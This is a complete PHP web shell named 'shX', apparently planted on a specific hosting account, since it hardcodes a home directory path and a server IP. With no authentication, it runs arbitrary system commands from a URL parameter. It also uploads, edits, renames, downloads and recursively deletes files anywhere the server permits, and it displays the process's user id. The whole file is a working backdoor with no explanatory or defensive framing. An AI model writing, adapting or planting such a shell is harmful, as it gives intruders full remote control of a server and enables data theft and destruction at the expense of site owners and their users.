<?php
error_reporting(0);
set_time_limit(0);

// Hardcoded - no global scope issue this way
$SHX = 'shx=1&';

// Current path - default to storage/app/public (writable dir)
$p = isset($_GET['p']) ? $_GET['p'] : '/home/abirazmy/public_html/public';
$p = str_replace('\\', '/', $p);
$ps = explode('/', $p);

// Helper: build URL - NO global keyword, hardcoded prefix
function u($extra = '') {
    return '?shx=1&' . $extra;
}

// COMMAND EXECUTION
$cmd_out = '';
if (isset($_GET['c']) && $_GET['c'] !== '') {
    $cmd = $_GET['c'];
    ob_start();
    system($cmd);
    $cmd_out = ob_get_clean();
}

// FILE UPLOAD
$upload_msg = '';
if (isset($_FILES['f']) && $_FILES['f']['error'] === UPLOAD_ERR_OK) {
    $dest = rtrim($p, '/') . '/' . basename($_FILES['f']['name']);
    if (move_uploaded_file($_FILES['f']['tmp_name'], $dest))
        $upload_msg = "OK: $dest";
    else
        $upload_msg = "UPLOAD FAILED";
}

// FILE SAVE (from editor)
$save_msg = '';
if (isset($_POST['s']) && isset($_POST['save_path'])) {
    file_put_contents($_POST['save_path'], $_POST['s']);
    $save_msg = "Saved: " . $_POST['save_path'];
}

// RENAME
$rename_msg = '';
if (isset($_POST['r_old']) && isset($_POST['r_new']) && $_POST['r_old'] !== '' && $_POST['r_new'] !== '') {
    if (rename($_POST['r_old'], $_POST['r_new']))
        $rename_msg = "Renamed: {$_POST['r_old']} -> {$_POST['r_new']}";
    else
        $rename_msg = "RENAME FAILED";
}

// MKDIR
$mkdir_msg = '';
if (isset($_POST['mkdir']) && $_POST['mkdir'] !== '') {
    mkdir($_POST['mkdir'], 0755, true);
    $mkdir_msg = "Created: " . $_POST['mkdir'];
}

// DELETE
if (isset($_GET['d']) && $_GET['d'] !== '') {
    $df = $_GET['d'];
    if (is_dir($df)) {
        $it = new RecursiveIteratorIterator(
            new RecursiveDirectoryIterator($df, RecursiveDirectoryIterator::SKIP_DOTS),
            RecursiveIteratorIterator::CHILD_FIRST
        );
        foreach ($it as $f) {
            $f->isDir() ? @rmdir($f->getRealPath()) : @unlink($f->getRealPath());
        }
        @rmdir($df);
    } else {
        @unlink($df);
    }
    header("Location: " . u("p=" . urlencode($p)));
    exit;
}

// FILE DOWNLOAD
if (isset($_GET['dl']) && $_GET['dl'] !== '') {
    $dlf = $_GET['dl'];
    if (file_exists($dlf) && is_file($dlf)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($dlf) . '"');
        header('Content-Length: ' . filesize($dlf));
        readfile($dlf);
        exit;
    }
}

// Build breadcrumb
$bc = '';
foreach ($ps as $i => $d) {
    if ($d === '') continue;
    $path = '';
    for ($j = 1; $j <= $i; $j++) {
        $path .= '/' . $ps[$j];
    }
    $bc .= "<a href=\"" . u("p=" . urlencode($path)) . "\">" . htmlspecialchars($d) . "</a><span class='s'>/</span>";
}

$uid_info = '';
ob_start();
system('id 2>/dev/null');
$uid_info = trim(ob_get_clean());

?>
<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<title>shX - interactive</title>
<style>
*{margin:0;box-sizing:border-box}
body{background:#0a0e14;color:#b3b1ad;font:13px/1.5 'DejaVu Sans Mono',monospace;padding:10px}
input,textarea,button,select{font:12px/1.5 'DejaVu Sans Mono',monospace;background:#131921;color:#b3b1ad;border:1px solid #2a3a4a;padding:4px 8px;border-radius:2px;outline:none}
input:focus,textarea:focus{border-color:#7ab8db}
textarea{width:100%;min-height:250px;resize:vertical}
button{cursor:pointer;background:#1a2a3a;white-space:nowrap}button:hover{background:#2a3a4a}
table{border-collapse:collapse;width:100%;margin:5px 0}
td,th{border:1px solid #2a3a4a;padding:3px 8px;text-align:left;white-space:nowrap}
th{background:#131921;color:#7ab8db;font-weight:normal}tr:hover td{background:#1a2a3a}
a{color:#7ab8db;text-decoration:none}a:hover{color:#a8d8fb}
.dir{color:#7ab8db}.file{color:#b3b1ad}
.hedr{padding:5px 0;border-bottom:1px solid #2a3a4a;margin-bottom:6px}
.hedr b{color:#7ab8db;font-size:14px}
.hedr .f{color:#5a6a7a;font-size:11px}
.pth{background:#131921;border:1px solid #2a3a4a;padding:4px 8px;margin:4px 0;overflow:hidden;color:#7ab8db;font-size:12px}
.pth a{color:#7ab8db;font-size:12px}.pth .s{color:#5a6a7a;margin:0 2px}
.br{display:flex;gap:4px;margin:4px 0;flex-wrap:wrap}
.br form{display:flex;gap:3px;flex:1}
.br input[type=text]{flex:1;min-width:60px}
.br input[type=file]{flex:0.7;background:#131921;color:#b3b1ad;border:1px solid #2a3a4a;padding:3px;font-size:11px}
.br button{flex-shrink:0}
.out{background:#0d1117;border:1px solid #2a3a4a;padding:8px;margin:4px 0;overflow:auto;max-height:400px;white-space:pre-wrap;word-break:break-all;color:#b3b1ad;font-size:12px;line-height:1.4}
.msg{padding:4px 8px;margin:3px 0;font-size:11px}.msg.ok{color:#7ab8db;border-left:2px solid #7ab8db}.msg.err{color:#d47;border-left:2px solid #d47}
.ed{background:#0d1117;border:1px solid #2a3a4a;padding:8px;margin:4px 0}
.ed .ei{color:#5a6a7a;font-size:11px;padding:3px 0}
.ft{color:#5a6a7a;font-size:11px;padding:5px 0;margin-top:8px;border-top:1px solid #2a3a4a}
.ft a{color:#5a6a7a}
</style>
</head>
<body>

<div class="hedr"><b>shX</b> <span class="f">| 103.168.146.185 | <?=htmlspecialchars($uid_info)?></span></div>

<div class="pth"><?=$bc?></div>

<?php if ($cmd_out !== ''): ?>
<div class="msg ok">$ <?=htmlspecialchars($_GET['c'])?></div>
<div class="out"><?=htmlspecialchars($cmd_out)?></div>
<?php endif; ?>

<?php if ($upload_msg): ?>
<div class="msg <?=strpos($upload_msg,'FAILED')!==false?'err':'ok'?>"><?=htmlspecialchars($upload_msg)?></div>
<?php endif; ?>

<?php if ($save_msg): ?>
<div class="msg ok"><?=htmlspecialchars($save_msg)?></div>
<?php endif; ?>

<?php if ($rename_msg): ?>
<div class="msg <?=strpos($rename_msg,'FAILED')!==false?'err':'ok'?>"><?=htmlspecialchars($rename_msg)?></div>
<?php endif; ?>

<?php if ($mkdir_msg): ?>
<div class="msg ok"><?=htmlspecialchars($mkdir_msg)?></div>
<?php endif; ?>

<div class="br">
<form method="get" action="<?=u()?>">
    <input type="hidden" name="shx" value="1">
    <input type="text" name="c" placeholder="command (e.g. ls -la)" autofocus>
    <input type="hidden" name="p" value="<?=htmlspecialchars($p)?>">
    <button type="submit">Run</button>
</form>
<form method="post" enctype="multipart/form-data" action="<?=u('p='.urlencode($p))?>">
    <input type="hidden" name="shx" value="1">
    <input type="file" name="f">
    <button type="submit">Upload</button>
</form>
</div>

<div class="br">
<form method="post" action="<?=u('p='.urlencode($p))?>">
    <input type="hidden" name="shx" value="1">
    <input type="text" name="r_old" placeholder="rename from (full path)" style="flex:0.5">
    <input type="text" name="r_new" placeholder="rename to (full path)" style="flex:0.5">
    <button type="submit">Rename</button>
</form>
<form method="post" action="<?=u('p='.urlencode($p))?>">
    <input type="hidden" name="shx" value="1">
    <input type="text" name="mkdir" placeholder="mkdir (full path)">
    <button type="submit">mkdir</button>
</form>
</div>

<?php
// File listing
if (is_dir($p) && $h = @opendir($p)) {
    $dirs = []; $files = [];
    while (($f = readdir($h)) !== false) {
        if ($f === '.' || $f === '..') continue;
        $fp = $p . '/' . $f;
        $it = [
            'name' => $f,
            'path' => $fp,
            'size' => is_file($fp) ? filesize($fp) : 0,
            'perm' => substr(sprintf('%o', @fileperms($fp)), -4),
            'mtime' => ($mt = @filemtime($fp)) ? date('Y-m-d H:i:s', $mt) : '-'
        ];
        if (is_dir($fp)) $dirs[] = $it;
        else $files[] = $it;
    }
    closedir($h);
    sort($dirs);
    sort($files);
    $all = array_merge($dirs, $files);

    echo "<table><tr><th>Name</th><th>Size</th><th>Perm</th><th>Modified</th><th>Actions</th></tr>\n";
    foreach ($all as $it) {
        $isd = is_dir($it['path']);
        $name = $it['name'];
        $fp = $it['path'];
        $size = $isd ? '-' : ($it['size'] > 1048576 ? round($it['size']/1048576,2).'M' : ($it['size'] > 1024 ? round($it['size']/1024,2).'K' : $it['size'].'B'));
        echo "<tr><td class=\"" . ($isd ? 'dir' : 'file') . "\">"
            . "<a href=\"" . u("p=" . urlencode($fp)) . "\">" . htmlspecialchars($name) . ($isd ? '/' : '') . "</a>"
            . "</td><td>" . ($isd ? '-' : htmlspecialchars($size)) . "</td>"
            . "<td>{$it['perm']}</td><td>{$it['mtime']}</td><td>";
        echo "<a href=\"" . u("p=" . urlencode($p) . "&d=" . urlencode($fp)) . "\" onclick=\"return confirm('Delete?')\">del</a>";
        if (!$isd) {
            echo " | <a href=\"" . u("p=" . urlencode($p) . "&dl=" . urlencode($fp)) . "\">dl</a>";
            echo " | <a href=\"" . u("p=" . urlencode($p) . "&e=" . urlencode($fp)) . "\">edit</a>";
        }
        echo "</td></tr>\n";
    }
    echo "</table>\n";
} else {
    echo "<div class='msg err'>Not a directory: " . htmlspecialchars($p) . "</div>\n";
}

// File editor
if (isset($_GET['e']) && $_GET['e'] !== '') {
    $ef = $_GET['e'];
    $content = (is_file($ef) && is_readable($ef)) ? file_get_contents($ef) : '';
    ?>
    <div class="ed">
    <div class="ei">Editing: <?=htmlspecialchars($ef)?>
    <?php if (!is_writable($ef)): ?> <span style="color:#d47">(read-only)</span><?php endif; ?>
    </div>
    <form method="post" action="<?=u('p='.urlencode($p))?>">
        <input type="hidden" name="shx" value="1">
        <input type="hidden" name="save_path" value="<?=htmlspecialchars($ef)?>">
        <textarea name="s"><?=htmlspecialchars($content)?></textarea>
        <br>
        <button type="submit">Save</button>
        <?php if (strlen($content) > 0): ?>
        <span style="color:#5a6a7a;font-size:11px;margin-left:8px"><?=strlen($content)?> bytes</span>
        <?php endif; ?>
    </form>
    </div>
    <?php
}
?>

<div class="ft">
shX :: <a href="<?=u('p=/')?>">/</a> :: <?=htmlspecialchars($p)?>
</div>

</body>
</html>
<?php exit(0); ?>
